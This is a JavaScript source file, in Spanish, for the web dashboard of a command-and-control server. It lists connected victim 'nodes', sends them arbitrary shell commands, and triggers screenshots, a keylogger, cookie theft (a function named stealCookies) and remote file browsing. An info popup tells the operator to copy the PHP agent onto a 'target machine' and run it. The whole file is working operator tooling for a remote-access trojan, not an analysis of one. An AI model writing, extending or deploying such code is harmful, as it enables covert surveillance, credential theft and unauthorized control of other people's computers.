// API Configuration
const API_BASE = window.location.origin + '/c2-api';
let token = '';

// Get token from session
fetch('get_token.php')
    .then(r => r.json())
    .then(data => {
        token = data.token;
        initApp();
    });

// Initialize App
function initApp() {
    loadDashboard();
    setupNavigation();
    startAutoRefresh();
}

// Navigation
function setupNavigation() {
    document.querySelectorAll('.nav-item[data-page]').forEach(item => {
        item.addEventListener('click', (e) => {
            e.preventDefault();
            const page = e.currentTarget.dataset.page;
            switchPage(page);
        });
    });
}

function switchPage(pageName) {
    // Update nav
    document.querySelectorAll('.nav-item').forEach(item => {
        item.classList.remove('active');
    });
    document.querySelector(`[data-page="${pageName}"]`).classList.add('active');
    
    // Update page
    document.querySelectorAll('.page').forEach(page => {
        page.classList.remove('active');
    });
    document.getElementById(`${pageName}-page`).classList.add('active');
    
    // Update title
    const titles = {
        dashboard: 'Dashboard',
        nodes: 'Nodos Conectados',
        commands: 'Ejecutar Comandos',
        advanced: 'Funciones Avanzadas',
        logs: 'Registro de Auditoría'
    };
    document.getElementById('page-title').textContent = titles[pageName];
    
    // Load page data
    switch(pageName) {
        case 'dashboard':
            loadDashboard();
            break;
        case 'nodes':
            loadNodes();
            break;
        case 'commands':
            loadCommands();
            loadNodesList();
            break;
        case 'advanced':
            loadNodesList();
            break;
        case 'logs':
            loadLogs();
            break;
    }
}

// Dashboard
async function loadDashboard() {
    try {
        const response = await fetch(`${API_BASE}/stats`, {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            const stats = await response.json();
            document.getElementById('total-nodes').textContent = stats.total_nodes || 0;
            document.getElementById('online-nodes').textContent = stats.online_nodes || 0;
            document.getElementById('total-commands').textContent = stats.total_commands || 0;
            document.getElementById('success-rate').textContent = (stats.success_rate || 0) + '%';
        }
    } catch (error) {
        console.error('Error loading stats:', error);
    }
    
    // Load recent nodes
    loadRecentNodes();
}

async function loadRecentNodes() {
    try {
        const response = await fetch(`${API_BASE}/nodes`, {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            const nodes = await response.json();
            const container = document.getElementById('nodes-list-preview');
            
            if (nodes.length === 0) {
                container.innerHTML = '<p style="color: #8b92b8; text-align: center; padding: 20px;">No hay nodos conectados</p>';
                return;
            }
            
            container.innerHTML = nodes.slice(0, 5).map(node => `
                <div style="background: #0a0e27; padding: 15px; border-radius: 8px; margin-bottom: 10px; display: flex; justify-content: space-between; align-items: center;">
                    <div>
                        <strong style="color: #00d4ff;">${node.hostname}</strong>
                        <span style="color: #8b92b8; margin-left: 10px;">${node.os}</span>
                    </div>
                    <span class="status-badge status-${node.status}">${node.status}</span>
                </div>
            `).join('');
        }
    } catch (error) {
        console.error('Error loading nodes:', error);
    }
}

// Nodes
async function loadNodes() {
    const container = document.getElementById('nodes-container');
    container.innerHTML = '<div class="loading">Cargando nodos</div>';
    
    try {
        const response = await fetch(`${API_BASE}/nodes`, {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            const nodes = await response.json();
            
            if (nodes.length === 0) {
                container.innerHTML = '<p style="color: #8b92b8; text-align: center; padding: 40px;">No hay nodos conectados. Ejecuta el agente en una máquina para conectarla.</p>';
                return;
            }
            
            container.innerHTML = nodes.map(node => `
                <div class="node-card">
                    <div class="node-header">
                        <h3>💻 ${node.hostname}</h3>
                        <span class="status-badge status-${node.status}">${node.status}</span>
                    </div>
                    <div class="node-info">
                        <span>🖥️ OS: ${node.os}</span>
                        <span>🌐 IP: ${node.ip}</span>
                        <span>📅 Visto: ${formatDate(node.last_seen)}</span>
                        <span>💾 CPU: ${node.cpu_usage || 0}%</span>
                        <span>🧠 RAM: ${node.memory_usage || 0}%</span>
                    </div>
                    <div class="node-actions">
                        <button class="btn btn-primary btn-sm" onclick="selectNodeForCommand('${node.id}')">⚡ Comando</button>
                        <button class="btn btn-danger btn-sm" onclick="deleteNode('${node.id}')">🗑️ Eliminar</button>
                    </div>
                </div>
            `).join('');
        }
    } catch (error) {
        container.innerHTML = '<p style="color: #ff4757; text-align: center; padding: 40px;">Error al cargar nodos</p>';
    }
}

function refreshNodes() {
    loadNodes();
}

async function deleteNode(nodeId) {
    if (!confirm('¿Eliminar este nodo?')) return;
    
    try {
        const response = await fetch(`${API_BASE}/nodes/${nodeId}`, {
            method: 'DELETE',
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            alert('✅ Nodo eliminado');
            loadNodes();
        }
    } catch (error) {
        alert('❌ Error al eliminar nodo');
    }
}

function selectNodeForCommand(nodeId) {
    switchPage('commands');
    setTimeout(() => {
        document.getElementById('target-node').value = nodeId;
    }, 100);
}

// Commands
async function loadNodesList() {
    try {
        const response = await fetch(`${API_BASE}/nodes`, {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            const nodes = await response.json();
            const selects = [
                'target-node',
                'screenshot-node',
                'keylogger-node',
                'cookie-node',
                'file-node'
            ];
            
            selects.forEach(selectId => {
                const select = document.getElementById(selectId);
                if (select) {
                    select.innerHTML = '<option value="">Seleccionar nodo...</option>' +
                        nodes.map(n => `<option value="${n.id}">${n.hostname} (${n.ip})</option>`).join('');
                }
            });
        }
    } catch (error) {
        console.error('Error loading nodes list:', error);
    }
}

async function executeCommand() {
    const nodeId = document.getElementById('target-node').value;
    const command = document.getElementById('command-input').value.trim();
    
    if (!nodeId) {
        alert('❌ Selecciona un nodo');
        return;
    }
    
    if (!command) {
        alert('❌ Escribe un comando');
        return;
    }
    
    try {
        const response = await fetch(`${API_BASE}/commands`, {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${token}`,
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ node_id: nodeId, command })
        });
        
        if (response.ok) {
            alert('✅ Comando enviado');
            document.getElementById('command-input').value = '';
            setTimeout(loadCommands, 1000);
        }
    } catch (error) {
        alert('❌ Error al enviar comando');
    }
}

async function loadCommands() {
    const container = document.getElementById('commands-list');
    container.innerHTML = '<div class="loading">Cargando comandos</div>';
    
    try {
        const response = await fetch(`${API_BASE}/commands`, {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            const commands = await response.json();
            
            if (commands.length === 0) {
                container.innerHTML = '<p style="color: #8b92b8; text-align: center; padding: 20px;">No hay comandos ejecutados</p>';
                return;
            }
            
            container.innerHTML = commands.slice(0, 20).map(cmd => `
                <div class="command-item">
                    <div class="command-header">
                        <span>📅 ${formatDate(cmd.timestamp)}</span>
                        <span class="status-badge ${cmd.status === 'executed' ? 'status-online' : 'status-offline'}">${cmd.status}</span>
                    </div>
                    <div class="command-text">${cmd.command}</div>
                    ${cmd.result ? `<div class="command-result">${cmd.result}</div>` : ''}
                </div>
            `).join('');
        }
    } catch (error) {
        container.innerHTML = '<p style="color: #ff4757; text-align: center; padding: 20px;">Error al cargar comandos</p>';
    }
}

// Advanced Features
async function captureScreenshot() {
    const nodeId = document.getElementById('screenshot-node').value;
    if (!nodeId) {
        alert('❌ Selecciona un nodo');
        return;
    }
    
    try {
        const response = await fetch(`${API_BASE}/screenshot`, {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${token}`,
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ node_id: nodeId })
        });
        
        if (response.ok) {
            alert('✅ Screenshot solicitado. Espera unos segundos y verifica en los comandos.');
        }
    } catch (error) {
        alert('❌ Error al solicitar screenshot');
    }
}

async function startKeylogger() {
    const nodeId = document.getElementById('keylogger-node').value;
    if (!nodeId) {
        alert('❌ Selecciona un nodo');
        return;
    }
    
    try {
        const response = await fetch(`${API_BASE}/keylogger`, {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${token}`,
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ node_id: nodeId, action: 'start' })
        });
        
        if (response.ok) {
            alert('✅ Keylogger iniciado');
        }
    } catch (error) {
        alert('❌ Error al iniciar keylogger');
    }
}

async function stopKeylogger() {
    const nodeId = document.getElementById('keylogger-node').value;
    if (!nodeId) {
        alert('❌ Selecciona un nodo');
        return;
    }
    
    try {
        const response = await fetch(`${API_BASE}/keylogger`, {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${token}`,
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ node_id: nodeId, action: 'stop' })
        });
        
        if (response.ok) {
            alert('✅ Keylogger detenido');
        }
    } catch (error) {
        alert('❌ Error al detener keylogger');
    }
}

async function stealCookies() {
    const nodeId = document.getElementById('cookie-node').value;
    if (!nodeId) {
        alert('❌ Selecciona un nodo');
        return;
    }
    
    try {
        const response = await fetch(`${API_BASE}/cookies/steal/${nodeId}`, {
            method: 'POST',
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            alert('✅ Extracción de cookies solicitada');
        }
    } catch (error) {
        alert('❌ Error al extraer cookies');
    }
}

async function browseFiles() {
    const nodeId = document.getElementById('file-node').value;
    const path = document.getElementById('file-path').value;
    
    if (!nodeId) {
        alert('❌ Selecciona un nodo');
        return;
    }
    
    try {
        const response = await fetch(`${API_BASE}/files/list`, {
            method: 'POST',
            headers: {
                'Authorization': `Bearer ${token}`,
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ node_id: nodeId, path: path || '/' })
        });
        
        if (response.ok) {
            alert('✅ Listado de archivos solicitado');
        }
    } catch (error) {
        alert('❌ Error al listar archivos');
    }
}

// Logs
async function loadLogs() {
    const container = document.getElementById('logs-container');
    container.innerHTML = '<div class="loading">Cargando logs</div>';
    
    try {
        const response = await fetch(`${API_BASE}/logs?limit=50`, {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        
        if (response.ok) {
            const logs = await response.json();
            
            if (logs.length === 0) {
                container.innerHTML = '<p style="color: #8b92b8; text-align: center; padding: 40px;">No hay logs</p>';
                return;
            }
            
            container.innerHTML = logs.map(log => `
                <div class="log-item">
                    <div class="log-info">
                        <div class="log-action">${log.action}</div>
                        <div class="log-details">
                            👤 ${log.username || 'Sistema'} | 
                            📝 ${log.details || 'Sin detalles'}
                        </div>
                    </div>
                    <div class="log-time">${formatDate(log.timestamp)}</div>
                </div>
            `).join('');
        }
    } catch (error) {
        container.innerHTML = '<p style="color: #ff4757; text-align: center; padding: 40px;">Error al cargar logs</p>';
    }
}

function refreshLogs() {
    loadLogs();
}

// Agent Info
function showAgentInfo() {
    const info = `
===========================================
    📥 INFORMACIÓN DEL AGENTE
===========================================

El agente está en: /app/agent.php

Para usarlo:

1. Copia agent.php a la máquina objetivo
2. Ejecuta: php agent.php

O visita:
http://localhost/c2-api/download-agent.php

El agente se conectará automáticamente a este servidor.
===========================================
    `;
    
    alert(info);
}

// Auto Refresh
function startAutoRefresh() {
    setInterval(() => {
        const activePage = document.querySelector('.page.active').id;
        if (activePage === 'dashboard-page') {
            loadDashboard();
        } else if (activePage === 'nodes-page') {
            loadNodes();
        }
    }, 10000); // Refresh every 10 seconds
}

// Utilities
function formatDate(dateString) {
    if (!dateString) return 'N/A';
    const date = new Date(dateString);
    const now = new Date();
    const diff = Math.floor((now - date) / 1000);
    
    if (diff < 60) return 'Ahora';
    if (diff < 3600) return `Hace ${Math.floor(diff / 60)} min`;
    if (diff < 86400) return `Hace ${Math.floor(diff / 3600)} horas`;
    return date.toLocaleDateString() + ' ' + date.toLocaleTimeString();
}
